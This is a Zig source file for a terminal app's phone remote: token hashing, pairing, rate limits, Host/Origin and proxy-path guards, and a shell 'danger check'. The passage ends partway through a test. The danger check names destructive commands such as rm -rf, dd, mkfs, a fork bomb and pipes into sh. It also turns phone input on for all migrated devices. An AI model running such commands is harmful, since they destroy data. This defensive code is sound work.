//! The phone remote's rules without any I/O (docs/mobile-remote/architecture.md): pairing tokens, per-device tokens stored as
//! hashes, expiry, rate limits, the danger check for `!` lines, `!` suggestions found in an agent reply, the proxy path
//! allow-list and the SSRF guard, the Host and Origin checks, and the state of the title-row chip. Pure Zig, unit tested.
const std = @import("std");
const Sha256 = std.crypto.hash.sha2.Sha256;

pub const port_main: u16 = 7681;
pub const port_dev: u16 = 7691;
pub const pair_ttl_s: i64 = 120;
pub const max_devices = 16;
pub const pair_bytes = 16;
pub const token_bytes = 32;
pub const cookie_name = "mt_dev";

// Tokens

pub fn hex(out: []u8, bytes: []const u8) []const u8 {
    const digits = "0123456789abcdef";
    for (bytes, 0..) |b, i| {
        out[2 * i] = digits[b >> 4];
        out[2 * i + 1] = digits[b & 15];
    }
    return out[0 .. 2 * bytes.len];
}

pub fn hashToken(token: []const u8) [32]u8 {
    var h: [32]u8 = undefined;
    Sha256.hash(token, &h, .{});
    return h;
}

fn unhex(out: []u8, text: []const u8) bool {
    if (text.len != 2 * out.len) return false;
    for (out, 0..) |*b, i| {
        const hi = std.fmt.charToDigit(text[2 * i], 16) catch return false;
        const lo = std.fmt.charToDigit(text[2 * i + 1], 16) catch return false;
        b.* = hi << 4 | lo;
    }
    return true;
}

fn same(a: [32]u8, b: [32]u8) bool {
    return std.crypto.timing_safe.eql([32]u8, a, b);
}

// Devices

pub const Device = struct {
    used: bool = false,
    /// 8 hex digits, public: it names the device in the cookie, the list and the audit log.
    id: [8]u8 = @splat('0'),
    name: [40]u8 = @splat(0),
    name_len: u8 = 0,
    /// SHA-256 of the 256-bit token. The token itself is never kept.
    hash: [32]u8 = @splat(0),
    created: i64 = 0,
    last_seen: i64 = 0,
    /// Read-only until the user turns input on for this device in Settings.
    input: bool = false,

    pub fn nameText(self: *const Device) []const u8 {
        return self.name[0..self.name_len];
    }
    pub fn idText(self: *const Device) []const u8 {
        return &self.id;
    }
};

pub const Limits = struct { idle_s: i64, abs_s: i64 };

pub const Check = union(enum) { ok: *Device, none, expired: *Device };

pub const Store = struct {
    devs: [max_devices]Device = @splat(.{}),

    pub fn count(self: *const Store) usize {
        var n: usize = 0;
        for (self.devs) |d| n += @intFromBool(d.used);
        return n;
    }

    /// Adds a device. `id_bytes` are 4 random bytes, `token_hex` the 64 digit token the cookie will carry. Null when full.
    pub fn add(self: *Store, id_bytes: [4]u8, name: []const u8, token_hex: []const u8, now: i64, input: bool) ?*Device {
        for (&self.devs) |*d| if (!d.used) {
            d.* = .{ .used = true, .created = now, .last_seen = now, .input = input, .hash = hashToken(token_hex) };
            _ = hex(&d.id, &id_bytes);
            d.name_len = cleanName(&d.name, name);
            return d;
        };
        return null;
    }

    pub fn find(self: *Store, id: []const u8) ?*Device {
        for (&self.devs) |*d| if (d.used and std.mem.eql(u8, &d.id, id)) return d;
        return null;
    }

    pub fn revoke(self: *Store, id: []const u8) bool {
        const d = self.find(id) orelse return false;
        d.* = .{};
        return true;
    }

    pub fn revokeAll(self: *Store) void {
        for (&self.devs) |*d| d.* = .{};
    }

    /// A cookie value `<id>.<token>`. The hash is compared in constant time; an unknown id and a wrong token give the same answer.
    pub fn check(self: *Store, cookie: []const u8, now: i64, lim: Limits) Check {
        const dot = std.mem.indexOfScalar(u8, cookie, '.') orelse return .none;
        const id = cookie[0..dot];
        const token = cookie[dot + 1 ..];
        if (id.len != 8 or token.len != 2 * token_bytes) return .none;
        const h = hashToken(token);
        var found: ?*Device = null;
        // Every slot is compared, so the time does not tell which id exists.
        for (&self.devs) |*d| {
            const hit = d.used and std.mem.eql(u8, &d.id, id) and same(d.hash, h);
            if (hit) found = d;
        }
        const d = found orelse return .none;
        if (now - d.last_seen > lim.idle_s or now - d.created > lim.abs_s) return .{ .expired = d };
        return .{ .ok = d };
    }
};

/// A device name: printable ASCII and UTF-8 letters, no tab, line break or control character; `Phone` when empty.
pub fn cleanName(out: *[40]u8, name: []const u8) u8 {
    var n: usize = 0;
    for (name) |c| {
        if (n >= out.len) break;
        if (c < 0x20 or c == 0x7f or c == '<' or c == '>' or c == '"' or c == '\\') continue;
        out[n] = c;
        n += 1;
    }
    var t = std.mem.trim(u8, out[0..n], " ");
    if (t.len == 0) t = "Phone";
    std.mem.copyForwards(u8, out[0..t.len], t);
    return @intCast(t.len);
}

// The file: one line per device, `id<TAB>name<TAB>hash<TAB>created<TAB>last_seen<TAB>input`. Hashes only, never tokens.

/// The first line of a file written since v3. A file without it came from the old read-only default: `load` turns Input on once.
const file_mark = "#v3\n";

pub fn serialize(store: *const Store, w: *std.Io.Writer) !void {
    try w.writeAll(file_mark);
    for (store.devs) |d| {
        if (!d.used) continue;
        var hb: [64]u8 = undefined;
        try w.print("{s}\t{s}\t{s}\t{d}\t{d}\t{d}\n", .{ d.id, d.nameText(), hex(&hb, &d.hash), d.created, d.last_seen, @intFromBool(d.input) });
    }
}

pub fn load(store: *Store, text: []const u8) void {
    store.* = .{};
    // shortcut: the old file does not say which phones had Input turned off by hand, so all of them get it on; later changes stick.
    const migrate = !std.mem.startsWith(u8, text, file_mark);
    var lines = std.mem.splitScalar(u8, text, '\n');
    var n: usize = 0;
    while (lines.next()) |line| {
        if (n >= max_devices or line.len == 0) continue;
        var f = std.mem.splitScalar(u8, line, '\t');
        const id = f.next() orelse continue;
        const name = f.next() orelse continue;
        const hh = f.next() orelse continue;
        const created = std.fmt.parseInt(i64, f.next() orelse continue, 10) catch continue;
        const seen = std.fmt.parseInt(i64, f.next() orelse continue, 10) catch continue;
        const iv: []const u8 = f.next() orelse "0";
        const input = migrate or (iv.len > 0 and iv[0] == '1');
        var d = Device{ .used = true, .created = created, .last_seen = seen, .input = input };
        if (id.len != 8) continue;
        @memcpy(&d.id, id);
        if (!unhex(&d.hash, hh)) continue;
        d.name_len = cleanName(&d.name, name);
        store.devs[n] = d;
        n += 1;
    }
}

// Pairing: one code at a time, 128 bits, two minutes, single use.

pub const Pairing = struct {
    active: bool = false,
    hash: [32]u8 = @splat(0),
    expires: i64 = 0,

    pub fn issue(self: *Pairing, token_hex: []const u8, now: i64) void {
        self.* = .{ .active = true, .hash = hashToken(token_hex), .expires = now + pair_ttl_s };
    }

    pub fn remaining(self: *const Pairing, now: i64) i64 {
        return if (self.active and now < self.expires) self.expires - now else 0;
    }

    /// True once for the right code inside its window; the code is used up either way a wrong or late try is not counted here.
    pub fn redeem(self: *Pairing, token: []const u8, now: i64) bool {
        if (!self.active) return false;
        if (now >= self.expires) {
            self.* = .{};
            return false;
        }
        if (!same(self.hash, hashToken(token))) return false;
        self.* = .{};
        return true;
    }

    pub fn cancel(self: *Pairing) void {
        self.* = .{};
    }
};

// Rate limits

pub const Limiter = struct {
    const Slot = struct { key: u64 = 0, start: i64 = 0, count: u32 = 0, fails: u32 = 0, fail_at: i64 = 0, locked_until: i64 = 0 };
    /// Failures older than this are forgotten, so a slow trickle of bad cookies never adds up to a lock.
    const fail_window_s: i64 = 10 * 60;
    slots: [16]Slot = @splat(.{}),

    fn slot(self: *Limiter, key: u64, now: i64) *Slot {
        var free: ?*Slot = null;
        var oldest: ?*Slot = null;
        for (&self.slots) |*s| {
            if (s.key == key and s.start != 0) return s;
            if (s.start == 0 and free == null) free = s;
            // A locked slot is evicted last: 16 other keys must not lift a lock.
            if (s.locked_until <= now and (oldest == null or s.start < oldest.?.start)) oldest = s;
        }
        const s = free orelse oldest orelse &self.slots[0];
        s.* = .{ .key = key, .start = now };
        return s;
    }

    /// One attempt for `key`: false when more than `max` fall into the same `window_s`.
    pub fn hit(self: *Limiter, key: u64, now: i64, max: u32, window_s: i64) bool {
        const s = self.slot(key, now);
        if (now - s.start >= window_s) {
            s.start = now;
            s.count = 0;
        }
        s.count += 1;
        return s.count <= max;
    }

    /// A read: it never takes a slot.
    pub fn locked(self: *const Limiter, key: u64, now: i64) bool {
        for (self.slots) |s| if (s.key == key and s.start != 0) return s.locked_until > now;
        return false;
    }

    /// A failed token check: 10 of them lock the key for 15 minutes.
    pub fn fail(self: *Limiter, key: u64, now: i64) void {
        const s = self.slot(key, now);
        if (now - s.fail_at > fail_window_s) s.fails = 0;
        s.fail_at = now;
        s.fails += 1;
        if (s.fails >= 10) {
            s.fails = 0;
            s.locked_until = now + 15 * 60;
        }
    }

    pub fn clear(self: *Limiter, key: u64) void {
        for (&self.slots) |*s| if (s.key == key) {
            s.fails = 0;
        };
    }

    /// The Mac user asked for a new pairing code: every lock and count goes.
    pub fn reset(self: *Limiter) void {
        self.slots = @splat(.{});
    }
};

pub fn keyOf(text: []const u8) u64 {
    return std.hash.Wyhash.hash(0x6d656f77, text);
}

// Host and Origin: a request must name this machine or a tailnet name, and a browser POST must come from the same site.

pub fn hostAllowed(host: []const u8) bool {
    var h = host;
    if (h.len > 0 and h[0] == '[') {
        const e = std.mem.indexOfScalar(u8, h, ']') orelse return false;
        return std.mem.eql(u8, h[0 .. e + 1], "[::1]");
    }
    if (std.mem.lastIndexOfScalar(u8, h, ':')) |c| h = h[0..c];
    if (std.mem.eql(u8, h, "127.0.0.1") or std.mem.eql(u8, h, "localhost")) return true;
    if (h.len > 6 and std.ascii.endsWithIgnoreCase(h, ".ts.net")) {
        for (h) |ch| if (!(std.ascii.isAlphanumeric(ch) or ch == '-' or ch == '.')) return false;
        return true;
    }
    return false;
}

fn isLoopbackHost(host: []const u8) bool {
    var h = host;
    if (std.mem.lastIndexOfScalar(u8, h, ':')) |c| if (h.len == 0 or h[0] != '[') {
        h = h[0..c];
    };
    return std.mem.eql(u8, h, "127.0.0.1") or std.mem.eql(u8, h, "localhost") or std.mem.startsWith(u8, h, "[::1]");
}

/// No Origin header (not a browser form or fetch from another page) passes; otherwise its host must equal the Host header.
/// Whether Tailscale Serve keeps the original Host header was not verified: if it names the loopback address instead, an Origin
/// that names a tailnet name still passes (the SameSite=Strict cookie is what keeps other sites out).
pub fn originOk(origin: ?[]const u8, host: []const u8) bool {
    const o = origin orelse return true;
    const sep = std.mem.indexOf(u8, o, "://") orelse return false;
    const oh = o[sep + 3 ..];
    if (std.ascii.eqlIgnoreCase(oh, host)) return true;
    return hostAllowed(oh) and !isLoopbackHost(oh) and isLoopbackHost(host);
}

// The proxy: `/p/<port>[/rest]`, or `/p/<port>/~<ticket>/rest`. Only ports of the user's tabs, always 127.0.0.1.

pub const ProxyPath = struct { port: u16, ticket: ?[]const u8, rest: []const u8 };

pub fn parseProxyPath(path: []const u8) ?ProxyPath {
    if (!std.mem.startsWith(u8, path, "/p/")) return null;
    const after = path[3..];
    const end = std.mem.indexOfAny(u8, after, "/?") orelse after.len;
    const ds = after[0..end];
    if (ds.len == 0 or ds.len > 5 or (ds.len > 1 and ds[0] == '0')) return null;
    const port = std.fmt.parseInt(u16, ds, 10) catch return null;
    if (port < 1024) return null;
    var rest = after[end..];
    var ticket: ?[]const u8 = null;
    if (std.mem.startsWith(u8, rest, "/~")) {
        const e2 = std.mem.indexOfAny(u8, rest[2..], "/?") orelse rest.len - 2;
        ticket = rest[2 .. 2 + e2];
        rest = rest[2 + e2 ..];
    }
    if (rest.len == 0) rest = "/";
    if (rest[0] == '?') return null;
    if (rest[0] != '/') return null;
    // A target such as `//host` or `/\host` could be read as another authority; dot segments could leave the app.
    if (rest.len > 1 and (rest[1] == '/' or rest[1] == '\\')) return null;
    for (rest) |c| if (c <= 0x20 or c == 0x7f or c == '\\') return null;
    if (std.mem.indexOf(u8, rest, "/../") != null or std.mem.endsWith(u8, rest, "/..") or std.mem.indexOf(u8, rest, "%2e%2e") != null or std.mem.indexOf(u8, rest, "%2E%2E") != null) return null;
    return .{ .port = port, .ticket = ticket, .rest = rest };
}

pub fn portAllowed(port: u16, tab_ports: []const u16, own_ports: []const u16) bool {
    for (own_ports) |p| if (p == port) return false;
    for (tab_ports) |p| if (p == port) return true;
    return false;
}

/// A line a person can read in full: valid UTF-8 with no control character, no C1 control, no zero-width or bidi-control
/// character (they hide or reorder text on the approval card). The Mac shows exactly what is typed.
pub fn printable(s: []const u8) bool {
    if (!std.unicode.utf8ValidateSlice(s)) return false;
    var it = std.unicode.Utf8View.initUnchecked(s).iterator();
    while (it.nextCodepoint()) |cp| {
        if (cp < 0x20 or cp == 0x7f or (cp >= 0x80 and cp <= 0x9f)) return false;
        if (cp == 0x00ad or cp == 0x061c or cp == 0x180e or cp == 0xfeff) return false;
        if (cp >= 0x200b and cp <= 0x200f) return false;
        if (cp >= 0x2028 and cp <= 0x202e) return false;
        if (cp >= 0x2060 and cp <= 0x206f) return false;
        if (cp >= 0xfff9 and cp <= 0xfffb) return false;
        if (cp >= 0xe0000 and cp <= 0xe0fff) return false;
    }
    return true;
}

// Danger check for a `!` line (the rules of the prototype, kept in one place).

fn word(tok: []const u8, w: []const u8) bool {
    return std.mem.eql(u8, tok, w);
}

fn hasFlag(toks: []const []const u8, comptime chars: []const u8) bool {
    for (toks) |t| {
        if (t.len < 2 or t[0] != '-') continue;
        if (t[1] == '-') {
            if (std.mem.startsWith(u8, t, "--force") or std.mem.eql(u8, t, "--recursive")) return true;
            continue;
        }
        for (t[1..]) |c| if (std.mem.indexOfScalar(u8, chars, std.ascii.toLower(c)) != null) return true;
    }
    return false;
}

pub fn isDangerous(cmd: []const u8) bool {
    if (cmd.len > 1000) return true; // too long to read: treat as risky
    var low: [1000]u8 = undefined;
    for (cmd, 0..) |c, i| low[i] = std.ascii.toLower(c);
    const text = low[0..cmd.len];
    if (std.mem.indexOf(u8, text, ":(){") != null or redirectsToFile(text)) return true;
    var i: usize = 0;
    var after_pipe = false;
    while (i <= text.len) {
        var j = i;
        while (j < text.len and std.mem.indexOfScalar(u8, "|;&\n", text[j]) == null) j += 1;
        const seg = text[i..j];
        var toks: [32][]const u8 = undefined;
        var n: usize = 0;
        var it = std.mem.tokenizeAny(u8, seg, " \t()`$'\"");
        while (it.next()) |t| {
            if (n == toks.len) break;
            toks[n] = t;
            n += 1;
        }
        if (n > 0 and segmentDanger(toks[0..n], after_pipe)) return true;
        after_pipe = j < text.len and text[j] == '|' and !(j + 1 < text.len and text[j + 1] == '|') and !(j > 0 and text[j - 1] == '|');
        i = j + 1;
        // `||` and `&&` leave an empty segment between the two characters.
    }
    return false;
}

/// True when the line writes to a file with `>` or `>>` (a truncation can destroy a file). `2>&1`, `>&2` and `> /dev/null` are fine.
fn redirectsToFile(text: []const u8) bool {
    var i: usize = 0;
    while (std.mem.indexOfScalarPos(u8, text, i, '>')) |p| {
        i = p + 1;
        var j = p + 1;
        if (j < text.len and text[j] == '>') j += 1;
        if (j < text.len and text[j] == '&') continue; // fd duplication such as 2>&1
        while (j < text.len and (text[j] == ' ' or text[j] == '\t')) j += 1;
        if (std.mem.startsWith(u8, text[j..], "/dev/null")) continue;
        return true;
    }
    return false;
}

/// The command word as a shell would run it: no leading backslash (`\rm`), no directory (`/bin/rm`).
fn norm(tok: []const u8) []const u8 {
    var t = tok;
    while (t.len > 0 and t[0] == '\\') t = t[1..];
    if (std.mem.lastIndexOfScalar(u8, t, '/')) |s| if (s + 1 < t.len) {
        t = t[s + 1 ..];
    };
    return t;
}

fn isAssignment(tok: []const u8) bool {
    const eq = std.mem.indexOfScalar(u8, tok, '=') orelse return false;
    if (eq == 0) return false;
    for (tok[0..eq]) |ch| if (!(std.ascii.isAlphanumeric(ch) or ch == '_')) return false;
    return true;
}

/// Shell words that can start a segment before the real command (`then rm -rf x`, `{ rm -rf x; }`, `! rm ...`).
fn isKeyword(tok: []const u8) bool {
    const kw = [_][]const u8{ "then", "do", "else", "elif", "if", "while", "until", "{", "(", "!" };
    for (kw) |k| if (std.mem.eql(u8, tok, k)) return true;
    return false;
}

fn segmentDanger(toks: []const []const u8, after_pipe: bool) bool {
    var k: usize = 0;
    // `sudo` itself is the danger; a leading `VAR=x`, `env`, `time`, `nice` prefix is skipped for the checks below.
    while (k < toks.len and (isAssignment(toks[k]) or word(norm(toks[k]), "env") or word(norm(toks[k]), "time") or word(norm(toks[k]), "nice") or word(norm(toks[k]), "nohup") or word(norm(toks[k]), "command") or word(norm(toks[k]), "builtin") or isKeyword(toks[k]))) k += 1;
    if (k >= toks.len) return false;
    const t = toks[k..];
    const c = norm(t[0]);
    // Lines that run other code or other commands are asked about: the check cannot read what they will do.
    if (word(c, "eval") or word(c, "xargs") or word(c, "exec") or word(c, "tee") or word(c, "truncate")) return true;
    if (word(c, "find")) {
        for (t[1..]) |a| if (word(a, "-delete") or std.mem.startsWith(u8, a, "-exec")) return true;
    }
    const interpreters = [_][]const u8{ "sh", "bash", "zsh", "dash", "fish", "python", "python3", "perl", "ruby", "node", "php", "osascript", "lua" };
    for (interpreters) |ip| if (word(c, ip) or (std.mem.startsWith(u8, c, "python") and std.mem.eql(u8, ip, "python"))) {
        for (t[1..]) |a| if (a.len >= 2 and a[0] == '-' and a[1] != '-' and (std.mem.indexOfAny(u8, a[1..], "ce") != null)) return true;
    };
    if (word(c, "mv") or word(c, "cp") or word(c, "ln")) {
        for (t[1..]) |a| if (std.mem.startsWith(u8, a, "/dev/")) return true;
    }
    if (word(c, "sudo") or word(c, "doas") or word(c, "su")) return true;
    if (after_pipe and (word(c, "sh") or word(c, "bash") or word(c, "zsh") or word(c, "dash") or word(c, "fish"))) return true;
    if (word(c, "rm") or word(c, "rmdir") or word(c, "shred")) return hasFlag(t[1..], "rf") or word(c, "shred");
    if (word(c, "dd")) {
        for (t[1..]) |a| if (std.mem.startsWith(u8, a, "if=") or std.mem.startsWith(u8, a, "of=")) return true;
    }
    if (std.mem.startsWith(u8, c, "mkfs") or word(c, "fdisk") or word(c, "diskutil") or word(c, "shutdown") or word(c, "reboot") or word(c, "halt")) return true;
    if (word(c, "chmod") or word(c, "chown")) {
        for (t[1..]) |a| if (word(a, "-r") or word(a, "--recursive") or word(a, "777") or word(a, "-rf")) return true;
    }
    if (word(c, "kubectl") or word(c, "helm") or word(c, "docker") or word(c, "terraform")) {
        for (t[1..]) |a| if (word(a, "delete") or word(a, "destroy") or word(a, "uninstall") or word(a, "rm") or word(a, "prune")) return true;
    }
    if (word(c, "git") and t.len > 1) {
        for (t[1..], 1..) |a, idx| {
            if (word(a, "push") and hasFlag(t[idx + 1 ..], "f")) return true;
            if (word(a, "reset") and idx + 1 < t.len and word(t[idx + 1], "--hard")) return true;
            if (word(a, "clean") and hasFlag(t[idx + 1 ..], "f")) return true;
            if (word(a, "checkout") and idx + 1 < t.len and word(t[idx + 1], ".")) return true;
        }
    }
    for (t, 0..) |a, idx| {
        if (word(a, "drop") and idx + 1 < t.len and (word(t[idx + 1], "table") or word(t[idx + 1], "database") or word(t[idx + 1], "schema"))) return true;
    }
    return false;
}

// `!` suggestions: from the text of the assistant's last reply (transcript) or from the screen.

pub const max_chips = 6;
pub const max_cmd = 400;

pub const Chip = struct {
    cmd: [max_cmd]u8 = undefined,
    len: u16 = 0,
    risk: bool = false,

    pub fn text(self: *const Chip) []const u8 {
        return self.cmd[0..self.len];
    }
};

fn looksLikeCommand(cmd: []const u8) bool {
    if (cmd.len == 0) return false;
    const c = cmd[0];
    if (!(std.ascii.isAlphabetic(c) or c == '.' or c == '/' or c == '~')) return false;
    // "! Important!" and "! note, this is prose": a first word of letters that ends in punctuation is not a command.
    const sp = std.mem.indexOfScalar(u8, cmd, ' ') orelse cmd.len;
    const first = cmd[0..sp];
    var k: usize = 0;
    while (k < first.len and std.ascii.isAlphabetic(first[k])) k += 1;
    if (k > 0 and k == first.len - 1 and std.mem.indexOfScalar(u8, if (sp == cmd.len) "!,.:;" else "!,:;", first[k]) != null) return false;
    return true;
}

fn addChip(out: *[max_chips]Chip, n: *usize, raw: []const u8) void {
    const cmd = std.mem.trim(u8, raw, " \t\r");
    if (n.* >= max_chips or cmd.len == 0 or cmd.len > max_cmd or !looksLikeCommand(cmd)) return;
    for (out[0..n.*]) |c| if (std.mem.eql(u8, c.text(), cmd)) return;
    var ch = Chip{ .len = @intCast(cmd.len), .risk = isDangerous(cmd) };
    @memcpy(ch.cmd[0..cmd.len], cmd);
    out[n.*] = ch;
    n.* += 1;
}

/// Candidates in `text`: a line that starts with `! `, inside a fence or not, and inline code `! cmd`. At most `max_chips`, no repeats.
pub fn detect(text: []const u8, out: *[max_chips]Chip) usize {
    var n: usize = 0;
    var lines = std.mem.splitScalar(u8, text, '\n');
    while (lines.next()) |raw| {
        const line = std.mem.trim(u8, raw, " \t\r");
        if (std.mem.startsWith(u8, line, "```")) continue;
        if (line.len > 2 and line[0] == '!' and (line[1] == ' ' or line[1] == '\t')) {
            addChip(out, &n, line[2..]);
            continue;
        }
        var rest = line;
        while (std.mem.indexOf(u8, rest, "`! ")) |p| {
            const body = rest[p + 3 ..];
            const e = std.mem.indexOfScalar(u8, body, '`') orelse break;
            addChip(out, &n, body[0..e]);
            rest = body[e + 1 ..];
        }
    }
    return n;
}

// The chip in the title row.

pub const ChipState = enum { setup, ready, connected, failed, off };

/// A row of the setup card. `failed` and `busy` are new in v2 (a `!` mark and a `...` mark).
pub const Step = enum { todo, done, unknown, failed, busy };

pub const ChipInput = struct {
    enabled: bool,
    bind_failed: bool,
    /// The setup state is `ready`, `phone_found` or `paired` (model/remote_setup.zig `isReady`).
    ready: bool,
    connected: u32,
};

pub fn chipState(in: ChipInput) ChipState {
    if (!in.enabled) return .off;
    if (in.bind_failed) return .failed;
    if (in.connected > 0) return .connected;
    if (!in.ready) return .setup;
    return .ready;
}

pub fn chipLabel(buf: []u8, s: ChipState, n: u32) []const u8 {
    return switch (s) {
        .setup => "Phone remote: setup not finished",
        .ready => "Phone remote: ready, waiting for a phone",
        .connected => std.fmt.bufPrint(buf, "Phone remote: {d} device{s} connected", .{ n, if (n == 1) "" else "s" }) catch "Phone remote: connected",
        .failed => "Phone remote: error",
        .off => "Phone remote: off",
    };
}

/// A `Location` value kept only when it points at the same server: a path stays under the prefix, `http://127.0.0.1:<port>/x`
/// or `http://localhost:<port>/x` becomes the prefixed path, anything else is dropped (null).
pub fn rewriteLocation(a: std.mem.Allocator, loc: []const u8, port: u16, prefix: []const u8) ?[]const u8 {
    if (loc.len == 0) return null;
    if (loc[0] == '/' and !(loc.len > 1 and (loc[1] == '/' or loc[1] == '\\'))) return std.fmt.allocPrint(a, "{s}{s}", .{ prefix, loc }) catch null;
    for ([_][]const u8{ "127.0.0.1", "localhost" }) |host| {
        const pre = std.fmt.allocPrint(a, "http://{s}:{d}", .{ host, port }) catch return null;
        if (std.mem.startsWith(u8, loc, pre) and (loc.len == pre.len or loc[pre.len] == '/' or loc[pre.len] == '?')) {
            const rest = loc[pre.len..];
            return std.fmt.allocPrint(a, "{s}{s}{s}", .{ prefix, if (rest.len == 0 or rest[0] == '?') "/" else "", rest }) catch null;
        }
    }
    return null;
}

/// A `Set-Cookie` value with its Path attribute and Domain replaced: the cookie belongs to this proxy path only.
pub fn rewriteCookie(a: std.mem.Allocator, v: []const u8, prefix: []const u8) ?[]const u8 {
    var out: std.ArrayList(u8) = .empty;
    var it = std.mem.splitScalar(u8, v, ';');
    var first = true;
    while (it.next()) |part| {
        const p = std.mem.trim(u8, part, " ");
        if (!first and (std.ascii.startsWithIgnoreCase(p, "path=") or std.ascii.startsWithIgnoreCase(p, "domain="))) continue;
        if (!first) out.appendSlice(a, "; ") catch return null;
        out.appendSlice(a, p) catch return null;
        first = false;
    }
    out.print(a, "; Path={s}/", .{prefix}) catch return null;
    return out.items;
}

/// Puts `<base href>` after `<head>` (or at the start when the page has none).
pub fn injectBase(a: std.mem.Allocator, page: []const u8, href: []const u8) ![]const u8 {
    var at: usize = 0;
    var i: usize = 0;
    while (i + 5 <= page.len and i < 4096) : (i += 1) {
        if (std.ascii.eqlIgnoreCase(page[i .. i + 5], "<head") and (i + 5 == page.len or page[i + 5] == '>' or std.ascii.isWhitespace(page[i + 5]))) {
            if (std.mem.indexOfScalarPos(u8, page, i, '>')) |gt| at = gt + 1;
            break;
        }
    }
    return std.fmt.allocPrint(a, "{s}<base href=\"{s}\">{s}", .{ page[0..at], href, page[at..] });
}

/// True when `path` is a regular file inside one of the folders artifacts live in (the real path is checked, so a symlink out is refused).
pub fn artifactPathOk(real: []const u8, home: []const u8) bool {
    // Only the file types the phone can show, so an index entry cannot point at a transcript or a settings file.
    var ext_ok = false;
    for ([_][]const u8{ ".html", ".htm", ".md", ".markdown", ".txt" }) |e| ext_ok = ext_ok or std.ascii.endsWithIgnoreCase(real, e);
    if (!ext_ok) return false;
    const roots = [_][]const u8{ "/.kiro/crew/artifacts/", "/.claude/" };
    for (roots) |r| {
        if (real.len > home.len + r.len and std.mem.startsWith(u8, real, home) and std.mem.startsWith(u8, real[home.len..], r)) return true;
    }
    return false;
}

pub const ServeParse = struct { step: Step, url_len: usize };

/// `tailscale serve status` prints `https://host.ts.net (tailnet only)` and `|-- / proxy http://127.0.0.1:7681`. A match on this
/// build's port is done; a readable answer without it is todo; anything else (daemon off, error text) is unknown.
pub fn parseServeStatus(out: []const u8, port: u16, url: *[120]u8) ServeParse {
    var needle_buf: [40]u8 = undefined;
    const needle = std.fmt.bufPrint(&needle_buf, "127.0.0.1:{d}", .{port}) catch return .{ .step = .unknown, .url_len = 0 };
    var last_url: []const u8 = "";
    var it = std.mem.splitScalar(u8, out, '\n');
    var readable = false;
    while (it.next()) |l0| {
        const l = std.mem.trim(u8, l0, " \t\r");
        if (std.mem.startsWith(u8, l, "https://") or std.mem.startsWith(u8, l, "http://")) {
            readable = true;
            const e = std.mem.indexOfAny(u8, l, " \t") orelse l.len;
            last_url = l[0..e];
        }
        if (std.mem.indexOf(u8, l, needle) != null) {
            const n = @min(last_url.len, url.len);
            @memcpy(url[0..n], last_url[0..n]);
            return .{ .step = .done, .url_len = n };
        }
        if (std.mem.indexOf(u8, l, "No serve config") != null) readable = true;
    }
    return .{ .step = if (readable) .todo else .unknown, .url_len = 0 };
}

// Tests

fn rep(comptime c: u8) [64]u8 {
    return @splat(c);
}

test "tokens are stored as hashes and a cookie finds its device" {
    var s = Store{};
    const tok = comptime rep('a');
    const d = s.add(.{ 1, 2, 3, 4 }, "Rohit's phone", &tok, 1000, false).?;
    try std.testing.expectEqualStrings("01020304", d.idText());
    try std.testing.expect(!std.mem.containsAtLeast(u8, std.mem.asBytes(d), 1, &tok));
    const lim = Limits{ .idle_s = 86400, .abs_s = 30 * 86400 };
    try std.testing.expect(s.check("01020304." ++ tok, 1100, lim) == .ok);
    try std.testing.expect(s.check("01020304." ++ (comptime rep('b')), 1100, lim) == .none);
    try std.testing.expect(s.check("99999999." ++ tok, 1100, lim) == .none);
    try std.testing.expect(s.check("nonsense", 1100, lim) == .none);
}

test "idle and absolute expiry" {
    var s = Store{};
    const tok = comptime rep('c');
    const d = s.add(.{ 9, 9, 9, 9 }, "p", &tok, 0, false).?;
    const lim = Limits{ .idle_s = 100, .abs_s = 1000 };
    const ck = "09090909." ++ tok;
    try std.testing.expect(s.check(ck, 50, lim) == .ok);
    d.last_seen = 50;
    try std.testing.expect(s.check(ck, 140, lim) == .ok);
    try std.testing.expect(s.check(ck, 151, lim) == .expired);
    d.last_seen = 1000;
    try std.testing.expect(s.check(ck, 1001, lim) == .expired);
}

test "revoke and kill switch" {
    var s = Store{};
    _ = s.add(.{ 1, 1, 1, 1 }, "a", &comptime rep('d'), 0, false).?;
    _ = s.add(.{ 2, 2, 2, 2 }, "b", &comptime rep('e'), 0, true).?;
    try std.testing.expectEqual(@as(usize, 2), s.count());
    try std.testing.expect(s.revoke("01010101"));
    try std.testing.expect(!s.revoke("01010101"));
    try std.testing.expectEqual(@as(usize, 1), s.count());
    s.revokeAll();
    try std.testing.expectEqual(@as(usize, 0), s.count());
}

test "the device file keeps hashes, round trips, and skips bad lines" {
    var s = Store{};
    _ = s.add(.{ 1, 2, 3, 4 }, "My\tphone\n", &comptime rep('f'), 5, true).?;
    var buf: [512]u8 = undefined;
    var w = std.Io.Writer.fixed(&buf);
    try serialize(&s, &w);
    const text = w.buffered();
    try std.testing.expect(std.mem.indexOf(u8, text, "ffffffffffffffff") == null);
    var t = Store{};
    load(&t, text);
    try std.testing.expectEqual(@as(usize, 1), t.count());
    try std.testing.expect(t.devs[0].input);
    try std.testing.expectEqualStrings("Myphone", t.devs[0].nameText());
    try std.testing.expect(std.mem.eql(u8, &t.devs[0].hash, &s.devs[0].hash));
    load(&t, "garbage\n01\tx\tzz\t1\t1\t0\n");
    try std.testing.expectEqual(@as(usize, 0), t.count());
}

test "an old device file (no mark) turns Input on once; a v3 file keeps a phone view-only" {
    var s = Store{};
    _ = s.add(.{ 1, 2, 3, 4 }, "old", &comptime rep('a'), 5, false).?;
    var buf: [512]u8 = undefined;
    var w = std.Io.Writer.fixed(&buf);
    try serialize(&s, &w);
    const v3 = w.buffered();
    try std.testing.expect(std.mem.startsWith(u8, v3, "#v3\n"));
    var t = Store{};
    load(&t, v3);
    try std.testing.expect(!t.devs[0].input);
    load(&t, v3["#v3\n".len..]); // the same line without the mark is the old format
    try std.testing.expectEqual(@as(usize, 1), t.count());
    try std.testing.expect(t.devs[0].input);
}

test "pairing code: single use, two minutes, wrong code does not use it up" {
    var p = Pairing{};
    p.issue("abc", 100);
    try std.testing.expectEqual(@as(i64, 120), p.remaining(100));
    try std.testing.expect(!p.redeem("abd", 101));
    try std.testing.expect(p.redeem("abc", 102));
    try std.testing.expect(!p.redeem("abc", 103));
    p.issue("xyz", 200);
    try std.testing.expect(!p.redeem("xyz", 320));
    try std.testing.expect(!p.active);
}

test "rate limits: attempts per window and the lock after ten failures" {
    var l = Limiter{};
    const k = keyOf("1.2.3.4");
    var i: u32 = 0;
    while (i < 5) : (i += 1) try std.testing.expect(l.hit(k, 10, 5, 60));
    try std.testing.expect(!l.hit(k, 11, 5, 60));
